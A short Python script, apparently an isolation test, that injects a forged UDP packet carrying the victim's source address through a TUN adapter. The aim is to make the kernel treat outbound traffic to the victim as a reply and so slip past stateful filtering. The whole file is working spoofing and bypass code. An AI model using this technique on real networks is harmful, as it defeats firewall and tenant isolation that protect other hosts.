#!/usr/bin/python3 -u
"""In the place of `alan`: tries to reach VICTIM (UDP port 9000) by making it look like an answer.

It writes a packet with the victim's address as sender into the adapter. If the kernel takes that for a connection from
the victim, a datagram to the victim counts as the answer and leaves.
"""
import fcntl, os, socket, struct, time
victim = socket.gethostbyname("victim")
open("/run/alan/address", "w").write("10.213.7.7")
tun = os.open("/dev/net/tun", os.O_RDWR)
fcntl.ioctl(tun, 0x400454CA, struct.pack("16sH22x", b"alan", 0x1001))
probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
me = socket.gethostbyname(socket.gethostname())
port = 20000
while True:
    port += 1
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.bind((me, port)); s.settimeout(1)
    header = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 32, 1, 0, 64, 17, 0, socket.inet_aton(victim), socket.inet_aton(me))
    total = sum(struct.unpack("!10H", header)); total = (total & 0xffff) + (total >> 16); total = (total & 0xffff) + (total >> 16)
    header = header[:10] + struct.pack("!H", ~total & 0xffff) + header[12:]
    os.write(tun, header + struct.pack("!HHHH", 9000, port, 12, 0) + b"fake")
    time.sleep(0.2)
    try:
        s.sendto(b"hello", (victim, 9000))
        while (data := s.recv(100)) == b"fake": pass
        print("REACHED", data.decode())
    except OSError as e: print("refused", type(e).__name__)
    s.close(); time.sleep(0.5)
